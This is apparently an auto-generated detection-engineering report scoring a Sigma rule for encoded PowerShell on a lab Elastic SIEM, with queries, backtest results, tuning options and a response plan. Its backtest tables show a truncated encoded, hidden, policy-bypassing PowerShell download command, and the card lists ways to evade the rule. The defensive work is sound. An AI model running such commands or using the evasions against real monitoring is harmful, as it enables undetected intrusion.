# DRAFT card: PowerShell Launched With an Encoded Command

**Deploy on: soc-lab-elastic**. soc-lab-elastic scores TUNE FIRST with 100.0% host coverage.

> This rule needs tuning and a telemetry improvement: validate the SYSTEM and svchost.exe concentrations, and restore a populated OriginalFileName-equivalent field or accept the resulting blind spot and case-sensitive executable matching. In this environment DRAFT places it as TUNE FIRST for soc-lab-elastic, not ready for immediate broad deployment until those issues are reviewed.

| Target | Role | Verdict | Queries run by |
|---|---|---|---|
| soc-lab-elastic | siem | TUNE FIRST | your agent (relay) |

Rule `rules/windows/process_creation/powershell_encoded_command.yml` (0d4e7c12-8a5b-4f3e-b2d1-9c6a3e8f7b02), level medium, tags attack.execution, attack.t1059.001, attack.defense-evasion, attack.t1027. Model your coding agent (via draft mcp). Generated 2026-11-26T23:12:25+00:00.

## soc-lab-elastic (siem, elastic) — TUNE FIRST

_Relay mode: DRAFT issued every query; your coding agent ran them and supplied the results. DRAFT computed every number from those results but could not independently verify them._

| Dimension | Score | Source | Why |
|---|---|---|---|
| Coverage | medium | code | alternative field `process.pe.original_file_name` populated on 0.0% of events; that branch of the rule is mostly blind |
| Precision | low | code | 620.0 hits / 1k hosts / day; top value of `user.name` holds 99% of hits; top value of `process.command_line` holds 100% of hits; top value of `process.parent.executable` holds 99% of hits |
| Robustness (STP) | 3/5 | **model** | The translated rule keys on PowerShell or pwsh executable identity plus encoded-command argument markers. That is characteristic of abuse of a pre-existing tool, but the Elastic translation uses case-sensitive process.executable after mapping from the missing caseless sub-field and case-sensitive LIKE matching for the command line; the weakest clause is therefore easy to evade without changing the objective. Telemetry is Sysmon process-creation data, which is stronger than application-level logging, but the missing OriginalFileName field removes a useful rename-resistant observable. |

**Translation** (pySigma)

- Backend: pySigma-backend-elasticsearch (ESQLBackend); pipelines: ecs_windows (pySigma-backend-elasticsearch); source: `soclab-sysmon`
- Mapping `process.executable.caseless` → `process.executable` (**proposed by translator, needs approval**): The candidate is populated on 100.0% of events and 100.0% of hosts, and contains the process executable path represented by the missing caseless sub-field. — side effect: loses case-insensitivity; matching on the base field is case-sensitive in ES|QL
- ⚠️ Fields this target doesn't have: `process.pe.original_file_name`. pySigma's query **would fail to run here as-is**; DRAFT measured it with them treated as absent (never matching).
- Translator notes: Approved-for-review mapping applied for this run: process.executable.caseless -> process.executable, with loss of case-insensitivity. No equivalent field was found for process.pe.original_file_name; it remains unresolved and needs telemetry/schema attention.

```
(ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")
```

**Coverage.** Fleet 50 hosts; 50 send this source (100.0%).

| Field | % events | % hosts | Evidence |
|---|---|---|---|
| `process.executable` | 100.0% | 100.0% | q6 |
| `process.pe.original_file_name` | 0.0% | 0.0% | q6 |
| `process.command_line` | 100.0% | 100.0% | q6 |

**Backtest** (7 days): 217 hits → **620.0** per 1k hosts/day; 44 hosts, 3 users.

`host.name`: top-1 3%, top-3 7% (q9)

| Value | Hits | Hosts |
|---|---|---|
| `WKS-2210` | 6 | 1 |
| `WKS-6007` | 5 | 1 |
| `WKS-6042` | 5 | 1 |
| `WKS-6021` | 5 | 1 |
| `WKS-6028` | 5 | 1 |
| `WKS-6035` | 5 | 1 |
| `WKS-6014` | 5 | 1 |
| `WKS-6049` | 5 | 1 |
| `WKS-6056` | 5 | 1 |
| `WKS-6000` | 5 | 1 |

`user.name`: top-1 99%, top-3 100% (q10)

| Value | Hits | Hosts |
|---|---|---|
| `SYSTEM` | 215 | 43 |
| `mkline` | 1 | 1 |
| `jparker` | 1 | 1 |

`process.command_line`: top-1 100%, top-3 100% (q11)

| Value | Hits | Hosts |
|---|---|---|
| `powershell.exe -NonInteractive -enc JABFAHIAcgBvAHIAQQBjAHQAaQBvAG4AUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwB0AG8AcAAnADsAJABzAHIAYwA9ACcAaAB0AHQAcAA6AC8ALwBzAGMAYwBtAC0AMAAxAC4AYwBvAHIAcAAuAGwAYQBiAC8AcwBjAHIAaQBwAHQAcwAvAGkAbgB2AGUAbgB0AG8AcgB5AC4AcABzADEAJwA7ACQAYgBvAGQAeQA9AEkAbgB2AG8AawBlAC0AUgBlAHMA` | 216 | 43 |
| `powershell.exe -nop -w hidden -ep bypass -enc JABFAHIAcgBvAHIAQQBjAHQAaQBvAG4AUAByAGUAZgBlAHIAZQBuAGMAZQA9ACcAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQAnADsAJAB3AD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAHcALgBIAGUAYQBkAGUAcgBzAC4AQQBkAGQAKAAnAFUAcwBlAHIALQBBAGcAZQBuAH` | 1 | 1 |

`process.parent.executable`: top-1 99%, top-3 100% (q12)

| Value | Hits | Hosts |
|---|---|---|
| `C:\Windows\System32\svchost.exe` | 215 | 43 |
| `C:\Windows\System32\wscript.exe` | 1 | 1 |
| `C:\Windows\System32\cmd.exe` | 1 | 1 |

**Tuning candidate (measured, not applied):** exclude `user.name` ∈ ['SYSTEM'] → 217 → 2 hits (−99.1%, q13). Why: SYSTEM accounts for the dominant user.name value among rule hits and is plausibly associated with scheduled or service-driven inventory activity; validate before excluding. Trade-off: An attacker executing through a SYSTEM service or scheduled task would be hidden by this exclusion.

**Tuning candidate (measured, not applied):** exclude `process.parent.executable` ∈ ['C:\\Windows\\System32\\svchost.exe'] → 217 → 2 hits (−99.1%, q14). Why: svchost.exe is the dominant parent process among rule hits and is plausibly associated with service-hosted inventory or management activity; validate before excluding. Trade-off: An attacker using a service-hosted or otherwise svchost-launched PowerShell process would be hidden by this exclusion.

**Evasions on this target**
- Change the executable casing so the case-sensitive process.executable match does not fire.
- Use an alternate PowerShell invocation or launcher that does not end in powershell.exe or pwsh.exe.
- Change the encoded-command switch spelling, casing, spacing, or argument layout so the literal LIKE patterns do not match.
- Use an alternate execution method or encode/decode the payload without the matched command-line markers.

<details><summary>Evidence: queries run on soc-lab-elastic</summary>

**q1** schema discovery (DRAFT keeps field names only and discards the row) (1 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | LIMIT 1
```
**q2** fleet host count (windows hosts) (1 rows, Nones)
```
FROM soclab-sysmon,soclab-winsecurity,soclab-powershell,soclab-dns,soclab-firewall,soclab-linuxauth | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | WHERE host.os.family == "windows" | STATS fleet_hosts = COUNT_DISTINCT(`host.name`) | LIMIT 1000
```
**q3** log source + field coverage (1 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.executable.caseless` = TO_STRING(NULL), `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | STATS events = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), f0_events = COUNT(`process.executable.caseless`), f0_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.executable.caseless` IS NOT NULL, f1_events = COUNT(`process.pe.original_file_name`), f1_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.pe.original_file_name` IS NOT NULL, f2_events = COUNT(`process.command_line`), f2_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.command_line` IS NOT NULL | LIMIT 1000
```
**q4** candidate field population (1 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | STATS events = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), f0_events = COUNT(`process.executable`), f0_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.executable` IS NOT NULL, f1_events = COUNT(`process.parent.executable`), f1_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.parent.executable` IS NOT NULL | LIMIT 1000
```
**q5** fleet host count (windows hosts) (1 rows, Nones)
```
FROM soclab-sysmon,soclab-winsecurity,soclab-powershell,soclab-dns,soclab-firewall,soclab-linuxauth | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | WHERE host.os.family == "windows" | STATS fleet_hosts = COUNT_DISTINCT(`host.name`) | LIMIT 1000
```
**q6** log source + field coverage (1 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | STATS events = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), f0_events = COUNT(`process.executable`), f0_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.executable` IS NOT NULL, f1_events = COUNT(`process.pe.original_file_name`), f1_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.pe.original_file_name` IS NOT NULL, f2_events = COUNT(`process.command_line`), f2_hosts = COUNT_DISTINCT(`host.name`) WHERE `process.command_line` IS NOT NULL | LIMIT 1000
```
**q7** backtest (probe window) (1 rows, 0.1s)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 1 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE ((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), users = COUNT_DISTINCT(`user.name`), first_seen = MIN(`@timestamp`), last_seen = MAX(`@timestamp`) | LIMIT 1000
```
**q8** backtest (full window) (1 rows, 0.1s)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE ((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), users = COUNT_DISTINCT(`user.name`), first_seen = MIN(`@timestamp`), last_seen = MAX(`@timestamp`) | LIMIT 1000
```
**q9** top values of host.name (10 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE ((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`) BY value = `host.name` | SORT hits DESC | LIMIT 10
```
**q10** top values of user.name (3 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE ((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`) BY value = `user.name` | SORT hits DESC | LIMIT 10
```
**q11** top values of process.command_line (2 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE ((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`) BY value = `process.command_line` | SORT hits DESC | LIMIT 10
```
**q12** top values of process.parent.executable (3 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE ((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`) BY value = `process.parent.executable` | SORT hits DESC | LIMIT 10
```
**q13** tuning test on user.name (1 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE (((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) AND (`user.name` IS NULL OR `user.name` NOT IN ("SYSTEM"))) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), users = COUNT_DISTINCT(`user.name`), first_seen = MIN(`@timestamp`), last_seen = MAX(`@timestamp`) | LIMIT 1000
```
**q14** tuning test on process.parent.executable (1 rows, Nones)
```
FROM soclab-sysmon | WHERE `@timestamp` >= TO_DATETIME("2026-07-28T00:00:00Z") - 7 days AND `@timestamp` < TO_DATETIME("2026-07-28T00:00:00Z") | EVAL `process.pe.original_file_name` = TO_STRING(NULL) | WHERE event.code == "1" AND event.provider == "Microsoft-Windows-Sysmon" | WHERE (((ends_with(process.executable, "\\powershell.exe") or ends_with(process.executable, "\\pwsh.exe") or process.pe.original_file_name in ("PowerShell.EXE", "pwsh.dll")) and (process.command_line like "* -enc *" or process.command_line like "* -encodedcommand *" or process.command_line like "* -ec *" or process.command_line like "* -e *")) AND (`process.parent.executable` IS NULL OR `process.parent.executable` NOT IN ("C:\\Windows\\System32\\svchost.exe"))) | STATS hits = COUNT(*), hosts = COUNT_DISTINCT(`host.name`), users = COUNT_DISTINCT(`user.name`), first_seen = MIN(`@timestamp`), last_seen = MAX(`@timestamp`) | LIMIT 1000
```
</details>

## ADS (model-written from the evidence above)

**Goal.** Detect PowerShell or pwsh process creation using encoded-command switches, a common way to conceal PowerShell payloads.

**Categorization.** Execution — Command and Scripting Interpreter: PowerShell (MITRE ATT&CK T1059.001).

**Strategy abstract.** The detection requires a PowerShell-family executable identity and a process command line containing one of the encoded-command switch markers.

**Technical context.** The rule runs on soclab-sysmon Sysmon process-creation events. The measured source covered 100.0% of the 50-host Windows fleet and 100.0% of 782 events; process.command_line was populated on 100.0% of events and hosts. The caseless executable field was unavailable and was mapped to process.executable, while process.pe.original_file_name was unavailable at 0.0% population.

**Blind spots and assumptions**
- The missing process.pe.original_file_name field removes rename-resistant matching.
- The mapped process.executable field is case-sensitive in this Elastic translation, so casing changes can evade it.
- Elastic LIKE matching on process.command_line is case-sensitive and only covers the listed literal switch patterns.
- The rule's 7-day load was 217 hits across 44 hosts and 3 users, dominated by SYSTEM and svchost.exe activity; exclusions would create attacker hiding places.

**False positives**
- SYSTEM-driven activity: 215 of 217 hits across 43 hosts.
- PowerShell launched by C:\Windows\System32\svchost.exe: 215 of 217 hits across 43 hosts.
- The remaining measured hits included users mkline and jparker, and parents wscript.exe and cmd.exe; validate these before tuning.

**Validation.** Run a controlled PowerShell encoded-command test that creates a benign observable process, then repeat with alternate casing and switch forms to verify both expected detection and known blind spots.

**Priority.** High-impact behavior, but TUNE FIRST because the measured load was 620.0 hits per 1,000 hosts per day and 99.1% of hits were attributable to the dominant SYSTEM and svchost.exe concentrations.

**Response**
- Confirm the process executable, parent process, user, host, and full command line.
- Decode the Base64 payload in a controlled analysis environment and identify contacted URLs, files, and follow-on actions.
- Determine whether the SYSTEM or svchost.exe context is an approved inventory or management workflow.
- Check for persistence, service creation, scheduled tasks, network connections, and related child processes.
- Contain the host and escalate for incident response when the encoded payload or launch context is unauthorized.

---
_Coverage, precision, verdicts and the deploy recommendation are computed by DRAFT code. Translation uses pySigma's published pipelines; translator-proposed mappings are listed for approval. Robustness and ADS text are model judgment. A human decides whether to deploy._
